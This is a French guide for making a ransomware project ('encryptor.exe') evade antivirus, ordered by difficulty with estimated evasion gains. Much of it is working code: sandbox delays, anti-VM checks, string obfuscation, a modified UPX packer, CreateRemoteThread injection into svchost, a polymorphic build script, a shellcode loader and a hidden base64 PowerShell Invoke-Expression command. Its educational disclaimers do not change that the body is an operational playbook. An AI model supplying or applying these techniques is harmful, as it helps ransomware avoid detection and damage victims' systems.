# Guide d'Amélioration de l'Évasion

Si vous voulez améliorer le taux d'évasion de votre projet, voici les étapes par ordre de difficulté.

## 🟢 Niveau Débutant (Impact : +5-10%)

### 1. Augmenter le Délai d'Exécution

**Modification dans `encryptor.cpp`** :

```cpp
// Ligne ~155, AVANT le chiffrement
// Augmenter le délai pour échapper aux sandboxes
AntiDetect::delayExecution(30);  // 30 secondes au lieu de 3

// Ajouter des opérations normales pendant le délai
for(int i = 0; i < 10; i++) {
    Sleep(3000);
    // Simuler activité normale
    GetTickCount();
    GetSystemTime(NULL);
}
```

### 2. Ajouter Plus de Vérifications Anti-VM

**Dans `crypto_utils.cpp`** :

```cpp
// Ajouter dans namespace AntiDetect

bool checkCPUCount() {
    SYSTEM_INFO sysInfo;
    GetSystemInfo(&sysInfo);
    // Les VMs ont souvent < 4 CPUs
    return sysInfo.dwNumberOfProcessors < 4;
}

bool checkDiskSize() {
    ULARGE_INTEGER freeBytesAvailable, totalBytes, totalFreeBytes;
    GetDiskFreeSpaceEx("C:\\", &freeBytesAvailable, &totalBytes, &totalFreeBytes);
    
    DWORDLONG totalGB = totalBytes.QuadPart / (1024 * 1024 * 1024);
    // Les VMs ont souvent < 60 GB
    return totalGB < 60;
}
```

### 3. Obfusquer Plus de Chaînes

**Toutes les chaînes visibles doivent être obfusquées** :

```cpp
// Au lieu de :
std::string email = "recovery@securemail.com";

// Utiliser :
const char enc_email[] = {0xD2, 0xCF, 0xC9, 0xCB, 0xD6, 0xCF, 0xD2, 0xDF, ...};
std::string email = ObfStr::deobfuscate(enc_email, sizeof(enc_email));
```

## 🟡 Niveau Intermédiaire (Impact : +15-25%)

### 4. Packer UPX Modifié

**Problème** : UPX standard est détecté
**Solution** : Modifier UPX

```bash
# Télécharger UPX source
git clone https://github.com/upx/upx.git
cd upx

# Modifier src/stub/src/*.S pour changer les signatures
# Compiler UPX modifié
make all

# Utiliser sur votre exe
./upx --best --ultra-brute encryptor.exe
```

### 5. Changer le Point d'Entrée (Entry Point)

**Utilisation de CFF Explorer** :

1. Ouvrir `encryptor.exe` dans CFF Explorer
2. Aller à "Optional Header"
3. Changer "AddressOfEntryPoint"
4. Ajouter du code mort au nouveau point d'entrée
5. Sauter vers le vrai code

### 6. Ajouter des Imports Légitimes

**Masquer les intentions** :

```cpp
// Ajouter des imports normaux qui ne seront jamais appelés
#include <winhttp.h>
#include <mmsystem.h>
#include <gdiplus.h>

// Ajouter du code mort qui utilise ces APIs
void legitFunction() {
    // Jamais appelé, mais présent dans les imports
    HINTERNET hSession = WinHttpOpen(L"Normal App", ...);
    PlaySound(TEXT("SystemAsterisk"), NULL, SND_ALIAS);
}
```

## 🔴 Niveau Avancé (Impact : +25-40%)

### 7. Injection dans un Processus Légitime

**Injecter dans svchost.exe ou explorer.exe** :

```cpp
bool InjectIntoProcess(const char* processName, LPVOID payload, SIZE_T payloadSize) {
    // 1. Trouver le processus cible
    DWORD pid = FindProcessId(processName);
    
    // 2. Ouvrir le processus
    HANDLE hProcess = OpenProcess(PROCESS_ALL_ACCESS, FALSE, pid);
    
    // 3. Allouer de la mémoire
    LPVOID remoteBuffer = VirtualAllocEx(hProcess, NULL, payloadSize,
                                         MEM_COMMIT, PAGE_EXECUTE_READWRITE);
    
    // 4. Écrire le payload
    WriteProcessMemory(hProcess, remoteBuffer, payload, payloadSize, NULL);
    
    // 5. Créer un thread distant
    HANDLE hThread = CreateRemoteThread(hProcess, NULL, 0,
                                       (LPTHREAD_START_ROUTINE)remoteBuffer,
                                       NULL, 0, NULL);
    
    return hThread != NULL;
}
```

### 8. Chiffrement Polymorphique

**Générer un exe différent à chaque compilation** :

```python
#!/usr/bin/env python3
# polymorphic_builder.py

import random
import string
import subprocess

def generate_random_string(length=10):
    return ''.join(random.choices(string.ascii_letters, k=length))

def modify_source():
    # Lire le source
    with open('encryptor.cpp', 'r') as f:
        code = f.read()
    
    # Ajouter des fonctions aléatoires inutiles
    junk_functions = ""
    for i in range(random.randint(5, 15)):
        func_name = generate_random_string()
        junk_functions += f"""
void {func_name}() {{
    int {generate_random_string()} = {random.randint(1, 1000)};
    for(int i = 0; i < {random.randint(10, 100)}; i++) {{
        {generate_random_string()} += i * {random.randint(1, 10)};
    }}
}}
"""
    
    # Insérer dans le code
    code = code.replace("// JUNK_INSERTION_POINT", junk_functions)
    
    # Sauvegarder
    with open('encryptor_modified.cpp', 'w') as f:
        f.write(code)

def compile():
    subprocess.run([
        'g++', '-O2', '-s', '-static',
        'encryptor_modified.cpp', 'crypto_utils.cpp',
        '-o', f'encryptor_{generate_random_string(8)}.exe',
        '-ladvapi32', '-lcrypt32'
    ])

if __name__ == '__main__':
    modify_source()
    compile()
    print("Polymorphic build complete!")
```

### 9. Shellcode Loader

**Charger le malware depuis un shellcode** :

```cpp
// Au lieu d'un exe normal, créer un loader minimal
int main() {
    // Shellcode du ransomware (généré avec msfvenom ou custom)
    unsigned char shellcode[] = { /* ... */ };
    
    // Allouer mémoire exécutable
    LPVOID mem = VirtualAlloc(NULL, sizeof(shellcode),
                             MEM_COMMIT | MEM_RESERVE,
                             PAGE_EXECUTE_READWRITE);
    
    // Copier le shellcode
    memcpy(mem, shellcode, sizeof(shellcode));
    
    // Exécuter
    ((void(*)())mem)();
    
    return 0;
}
```

## ⚫ Niveau Expert (Impact : +40-60%)

### 10. Rootkit en Mode Noyau

**⚠️ Extrêmement complexe et dangereux !**

- Nécessite signature de driver
- Opère au niveau du noyau
- Peut rendre le système instable
- **NON recommandé pour un projet éducatif**

### 11. Signature de Code Valide

**Option 1 : Acheter un certificat légitime**
- Coût : 200-400€/an
- Processus de vérification d'identité
- Impact massif sur l'évasion (+30-40%)

**Option 2 : Utiliser un certificat volé/leaked**
- ⚠️ ILLÉGAL - Ne pas faire !
- Révoqué rapidement
- Conséquences légales graves

### 12. Living Off the Land (LOLBins)

**Utiliser des outils Windows natifs** :

```cpp
// Au lieu d'un exe, utiliser PowerShell
system("powershell.exe -ExecutionPolicy Bypass -WindowStyle Hidden "
       "-Command \"$code = [System.Text.Encoding]::UTF8.GetString("
       "[System.Convert]::FromBase64String('...'))"
       "); Invoke-Expression $code\"");
```

## 📊 Tableau Récapitulatif

| Technique | Difficulté | Temps | Impact | Risque Détection |
|-----------|-----------|-------|--------|------------------|
| Délais accrus | 🟢 Facile | 30 min | +5% | Faible |
| Anti-VM amélioré | 🟢 Facile | 1-2h | +8% | Faible |
| Obfuscation chaînes | 🟢 Facile | 2-3h | +7% | Faible |
| UPX modifié | 🟡 Moyen | 4-6h | +15% | Moyen |
| Entry point modifié | 🟡 Moyen | 2-3h | +10% | Moyen |
| Imports légitimes | 🟡 Moyen | 1-2h | +8% | Faible |
| Injection processus | 🔴 Difficile | 8-12h | +25% | Élevé |
| Polymorphisme | 🔴 Difficile | 6-10h | +20% | Moyen |
| Shellcode loader | 🔴 Difficile | 6-8h | +18% | Élevé |
| Rootkit | ⚫ Expert | Semaines | +40% | Très élevé |
| Code signing | ⚫ Expert | $ + jours | +35% | Faible |
| LOLBins | 🔴 Difficile | 4-6h | +22% | Moyen |

## 🎯 Plan d'Action Recommandé

### Pour Atteindre 70-80% d'Évasion

**Phase 1 : Améliorations Rapides (4-6 heures)**
1. Augmenter les délais
2. Améliorer anti-VM
3. Obfusquer toutes les chaînes

**Phase 2 : Techniques Intermédiaires (8-12 heures)**
4. Packer UPX modifié
5. Modifier entry point
6. Ajouter imports légitimes

**Phase 3 : Si Besoin (16-24 heures)**
7. Injection de processus
8. Polymorphisme basique

## ⚠️ Avertissements Importants

```
⚖️ LÉGAL :
- Toutes ces techniques sont pour l'ÉDUCATION uniquement
- Ne jamais utiliser sur des systèmes non autorisés
- Certaines techniques (rootkit, certificats volés) sont ILLÉGALES

🎓 ACADÉMIQUE :
- Pour votre projet, les techniques de base suffisent
- L'objectif est la COMPRÉHENSION, pas l'optimisation maximale
- Documentez ce que vous apprenez

🛡️ ÉTHIQUE :
- Ces connaissances servent à DÉFENDRE, pas attaquer
- Restez dans le cadre légal
- Respectez les systèmes et données des autres
```

## 📚 Ressources pour Approfondir

- **Practical Malware Analysis** (Livre)
- **The Art of Memory Forensics** (Livre)
- **Malware Data Science** (Livre)
- **MITRE ATT&CK** - Defense Evasion (T1027, T1055, T1140)
- **0xpat.github.io** - Malware development blog

---

**Conseil Final** :

Pour un projet éducatif, **40-60% d'évasion est suffisant** et démontre la compréhension des concepts. N'investissez dans des techniques avancées que si :
1. Vous avez le temps
2. Vous voulez approfondir vos connaissances
3. Votre audit le valorise

**La qualité de la documentation et la compréhension des concepts comptent plus que le taux d'évasion absolu ! 🎓**
